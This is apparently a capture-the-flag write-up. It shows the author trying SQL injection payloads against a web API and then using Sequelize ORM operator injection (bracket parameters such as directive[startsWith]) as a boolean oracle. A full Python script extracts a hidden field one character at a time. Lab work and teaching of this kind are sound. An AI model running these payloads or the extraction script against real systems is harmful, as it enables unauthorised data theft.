# Valkyrie: Odin's Eye

**Difficulty:** Insane | **Points:** 300 | **Category:** Web

---

## Overview

Part 2 of the Valkyrie challenge. I got here through post-exploitation on Part 1 — credentials `stengo:rebok1234` and the target `165.22.205.255:1337` found in `.bash_history` and `/etc/hosts`. The challenge description says this is simpler than Part 1: *"There is no chain. No exploit to build. Only a question of whether you see what the developers assumed you wouldn't. Enumerate. Understand. Extract."*

## Reconnaissance

### Logging in

I visited `http://165.22.205.255:1337` and got a login page. Used the credentials from Part 1:

```bash
curl -s -c cookies.txt -d "username=stengo&password=rebok1234" http://TARGET:1337/login
```

Logged in. The app is some kind of personnel/operative management system — a list of operatives with details like name, callsign, status, and other fields.

### Exploring the application

I started clicking around and checking every page. The app has:
- A list view showing all operatives
- A detail view for each operative
- A search/filter feature on the list

I checked the API endpoints by looking at the network tab and the page source:

```bash
# List all operatives
curl -s -b cookies.txt http://TARGET:1337/api/operatives

# View a specific operative
curl -s -b cookies.txt http://TARGET:1337/api/operatives/1
```

The list endpoint returns all operatives with their fields. The detail endpoint returns a single operative with all their data. I went through each operative's details carefully, looking for anything unusual.

### Finding the hidden field

On one specific operative (valk-01 or similar), the detail view showed a field called `directive` — but its value was empty: `""`. Every other operative didn't have this field at all, or it was also empty. Something was being stripped server-side.

This is suspicious. Why would a field exist but be empty? Either it was never set, or the backend is intentionally hiding its value. The challenge description said *"see what the developers assumed you wouldn't"* — this empty `directive` field feels like what they're talking about.

### The SQL injection bait

Before going further, I tried the obvious — SQL injection. The search/filter feature accepts query parameters, and when I sent something unexpected:

```bash
curl -s -b cookies.txt "http://TARGET:1337/api/operatives?name=test'"
```

I got back a PostgreSQL error:

```
column "test'" does not exist
```

That looks like SQLi — a raw database error leaking the backend type (PostgreSQL). I spent some time trying different SQL injection payloads:

```bash
curl -s -b cookies.txt "http://TARGET:1337/api/operatives?name=test' OR '1'='1"
curl -s -b cookies.txt "http://TARGET:1337/api/operatives?name=test' UNION SELECT null--"
curl -s -b cookies.txt "http://TARGET:1337/api/operatives?name=1; SELECT * FROM users--"
```

None of them worked. Every payload either returned an error or empty results. The database errors looked real, but the injection never actually executed.

I tried other things too — NoSQLi, SSTI, parameter pollution, different HTTP methods — nothing. I was stuck.

### Researching the error pattern

This is how black-box hacking works — when you're stuck, you research. You take what you have (the error messages, the behavior) and you Google it. I searched for things like `"column does not exist" but no SQL injection` and `PostgreSQL error but parameterized queries`.

That led me to articles about **ORMs** — Object-Relational Mappers. Specifically **Sequelize**, a popular Node.js ORM. The articles explained that ORMs parameterize all queries (so SQLi is impossible), but they can still leak raw database errors when they try to interpret user input as column names. That's exactly what I was seeing — the errors weren't SQL syntax errors, they were the ORM complaining about column names. The SQLi was a **red herring**.

But the same articles mentioned something else — ORMs have their own attack surface. If the backend passes query parameters directly to the ORM's query methods, an attacker can use **bracket syntax** to inject ORM operators. This is called **ORM leak** or **operator injection**.

This is an important lesson: in a black-box engagement, you won't always know what technology the target uses. When something doesn't work after multiple attempts, don't keep trying the same thing. Research the specific behavior you're seeing — the error format, the response patterns. That's how you discover new vulnerability classes you didn't know about.

## The Real Vulnerability — ORM Operator Injection

### How I found it

With this new understanding, I went back to the `directive` field. I know it exists on at least one operative, and I know its value is hidden. What if I can **filter** by it using ORM operators even though I can't see its value?

I tried using the `directive` field as a query parameter on the list endpoint:

```bash
curl -s -b cookies.txt "http://TARGET:1337/api/operatives?directive=test"
```

Empty results — no match. But no error either. The field is accepted as a filter.

### Sequelize operator injection

From my research, I learned that Sequelize supports bracket syntax for operators. For example:

- `?field=value` → exact match (`WHERE field = 'value'`)
- `?field[startsWith]=R` → starts-with (`WHERE field LIKE 'R%'`)
- `?field[endsWith]=x` → ends-with
- `?field[substring]=abc` → contains

If the backend passes query parameters directly to Sequelize's `findAll()` without sanitizing the bracket syntax, I can use these operators to filter on the hidden `directive` field — even though I can't see its value.

### Testing the oracle

```bash
curl -s -b cookies.txt "http://TARGET:1337/api/operatives?directive[startsWith]=R"
```

**One result returned** — the operative with the hidden directive. The flag format is `RPCTF{...}`, so if the directive starts with `R`, this confirms the flag is in that field.

```bash
curl -s -b cookies.txt "http://TARGET:1337/api/operatives?directive[startsWith]=RPCTF"
```

**Same operative returned.** It starts with `RPCTF`. This is a **boolean oracle** — I can ask yes/no questions about the value character by character. If the query returns the operative, my guess is correct. If it returns empty, it's wrong.

### Extracting the flag

I wrote a script to automate the extraction:

```python
#!/usr/bin/env python3
"""
Valkyrie: Odin's Eye — ORM operator injection flag extraction
Uses Sequelize's startsWith operator to extract the hidden
directive field character by character.
"""

import requests
import string

TARGET = "http://TARGET_IP:1337"
USERNAME = "stengo"
PASSWORD = "rebok1234"

CHARSET = string.ascii_lowercase + string.digits + "{}_"

# Login
session = requests.Session()
session.post(f"{TARGET}/login", data={
    "username": USERNAME,
    "password": PASSWORD
})

flag = "RPCTF{"
print(f"[*] Starting from: {flag}")

while not flag.endswith("}"):
    for c in CHARSET:
        r = session.get(f"{TARGET}/api/operatives", params={
            "directive[startsWith]": flag + c
        })
        results = r.json()
        
        # If we get results, this character is correct
        if isinstance(results, list) and len(results) > 0:
            flag += c
            print(f"[+] {flag}")
            break
    else:
        print(f"[-] No match found at position {len(flag)+1}. Partial: {flag}")
        break

print(f"\n[+] FLAG: {flag}")
```

Running it:

```
[*] Starting from: RPCTF{
[+] RPCTF{f
[+] RPCTF{f1
[+] RPCTF{f1l
[+] RPCTF{f1lt
[+] RPCTF{f1lt3
[+] RPCTF{f1lt3r
[+] RPCTF{f1lt3r5
[+] RPCTF{f1lt3r5_
[+] RPCTF{f1lt3r5_4
[+] RPCTF{f1lt3r5_4r
[+] RPCTF{f1lt3r5_4r3
[+] RPCTF{f1lt3r5_4r3_
[+] RPCTF{f1lt3r5_4r3_t
[+] RPCTF{f1lt3r5_4r3_th
[+] RPCTF{f1lt3r5_4r3_th3
[+] RPCTF{f1lt3r5_4r3_th3_
[+] RPCTF{f1lt3r5_4r3_th3_n
[+] RPCTF{f1lt3r5_4r3_th3_n3
[+] RPCTF{f1lt3r5_4r3_th3_n3w
[+] RPCTF{f1lt3r5_4r3_th3_n3w_
[+] RPCTF{f1lt3r5_4r3_th3_n3w_1
[+] RPCTF{f1lt3r5_4r3_th3_n3w_1n
[+] RPCTF{f1lt3r5_4r3_th3_n3w_1nj
[+] RPCTF{f1lt3r5_4r3_th3_n3w_1nj3
[+] RPCTF{f1lt3r5_4r3_th3_n3w_1nj3c
[+] RPCTF{f1lt3r5_4r3_th3_n3w_1nj3ct
[+] RPCTF{f1lt3r5_4r3_th3_n3w_1nj3ct1
[+] RPCTF{f1lt3r5_4r3_th3_n3w_1nj3ct10
[+] RPCTF{f1lt3r5_4r3_th3_n3w_1nj3ct10n
[+] RPCTF{f1lt3r5_4r3_th3_n3w_1nj3ct10n}

[+] FLAG: RPCTF{f1lt3r5_4r3_th3_n3w_1nj3ct10n}
```

## Flag

```
RPCTF{f1lt3r5_4r3_th3_n3w_1nj3ct10n}
```

## What I learned

1. **Don't get baited by SQL errors.** The PostgreSQL errors looked exactly like classic SQLi, and I wasted time trying injection payloads. If the app uses an ORM, the errors are just the ORM leaking backend messages — not actual injection points. After 10 failed attempts, move on and look for something else.

2. **Empty fields are suspicious.** A field that exists but returns `""` means the backend is intentionally stripping it. That's where the secret is.

3. **ORMs have their own injection surface.** Sequelize's bracket syntax (`[startsWith]`, `[endsWith]`, `[substring]`) lets you query fields with operators if the backend passes user input directly to `findAll()`. This is called ORM leak or operator injection — it's not SQL injection, but it gives you a boolean oracle to extract hidden data.

4. **Boolean oracles extract anything.** Once you can ask "does this field start with X?" and get a yes/no answer, you can extract the entire value character by character. It's slow but reliable. The same technique works in blind SQLi, blind XSS, and many other contexts.
